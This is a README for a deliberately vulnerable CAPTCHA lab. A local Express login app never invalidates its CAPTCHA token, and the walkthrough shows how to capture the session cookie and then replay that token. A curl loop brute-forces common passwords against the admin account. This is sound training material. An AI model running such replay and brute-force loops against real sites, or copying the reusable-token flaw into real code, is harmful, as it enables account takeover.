# Insecure CAPTCHA Bypass Lab

This repository demonstrates how a logic flaw in CAPTCHA implementation enables replay attacks and brute-force attempts. It contains two services:

- `vulnerable-app` — Node.js/Express app with an intentionally insecure CAPTCHA on the login page (http://localhost:3000).
- `attacker-box` — Static frontend that helps capture the session cookie and CAPTCHA token (http://localhost:3001).

## Prerequisites

- Docker and Docker Compose
- Optional: Node.js 18+ (only if running the vulnerable app locally instead of Docker)

## Quick Start (Docker Compose)

1. From the project root, start the services:
   
   ```sh
   docker compose up -d
   ```

2. Open the apps:
   - Vulnerable app (login): `http://localhost:3000/login`
   - Attacker box: `http://localhost:3001`

3. Capture the session and CAPTCHA:
   - On `http://localhost:3000/login`, copy the CAPTCHA value displayed.
   - Open your browser dev tools → Application/Storage → Cookies → `http://localhost:3000` → copy the `connect.sid` cookie value.
   - Go to `http://localhost:3001` and paste both values into the inputs, then click “Store Session + CAPTCHA”.

4. Replay the CAPTCHA using curl (demonstration):
   - Replace `<SID>` with the `connect.sid` value, and `<CAPTCHA>` with the code you copied.
   
   ```sh
   curl -i -X POST http://localhost:3000/login \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -H "Cookie: connect.sid=<SID>" \
     --data "username=admin&password=password123&captcha=<CAPTCHA>"
   ```

   - Repeat the same request with different passwords to observe that the CAPTCHA is accepted again and again:

   ```sh
   for pwd in admin123 password password123 12345678 qwerty letmein; do \
     curl -s -X POST http://localhost:3000/login \
       -H "Content-Type: application/x-www-form-urlencoded" \
       -H "Cookie: connect.sid=<SID>" \
       --data "username=admin&password=$pwd&captcha=<CAPTCHA>" | head -n 20; \
     echo "\n---- Tried password: $pwd ----\n"; \
   done
   ```

   You will see either a successful login or “Invalid Credentials”, but the CAPTCHA validation continues to pass for every attempt using the same token.

## Alternate: Run the Vulnerable App Locally

If you prefer not to use Docker for the vulnerable app:

```sh
cd vulnerable-app
npm install
npm start
```

This starts `http://localhost:3000`. The attacker-box is best run via Docker (as above), but you can also serve it with any static web server (e.g., `npx serve attacker-box`).

## How the Vulnerability Works

- The CAPTCHA token is stored in the session and is never invalidated after use.
- The `POST /login` handler only checks `req.session.captcha === captcha` and allows unlimited reuse.
- Because the token persists for the entire session, bots can replay it across many requests, effectively bypassing CAPTCHA protections.

## Troubleshooting

- If you see errors like `ENOENT: no such file or directory, stat '/app/public/index.html'`:
  - Rebuild the images so static assets are copied into the container:
    
    ```sh
    docker compose build vulnerable-app
    docker compose up -d vulnerable-app
    ```

- If the CAPTCHA doesn’t change when you reload and you want it to (for testing different modes):
  - The lab is configured to keep a static CAPTCHA per session to demonstrate the replay flaw.
  - To regenerate per reload, change the `GET /login` handler to assign a fresh token on each request, then restart the app.

## Cleaning Up

Stop and remove containers:

```sh
docker compose down
```

